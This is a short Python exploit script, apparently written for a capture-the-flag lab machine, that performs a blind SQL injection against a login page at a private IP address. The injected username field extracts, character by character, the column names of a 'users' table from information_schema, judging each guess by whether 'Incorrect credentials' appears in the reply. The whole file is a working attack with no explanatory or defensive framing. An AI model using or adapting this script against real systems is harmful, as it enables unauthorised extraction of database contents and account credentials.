#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    column = ""

    p2 = log.progress("Column")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(column_name, %d, 1)  from information_schema.columns where table_schema = 'writer' and table_name = 'users' limit 2, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                column += character
                p2.status(column)
                break

if __name__ == '__main__':

    makeRequest()

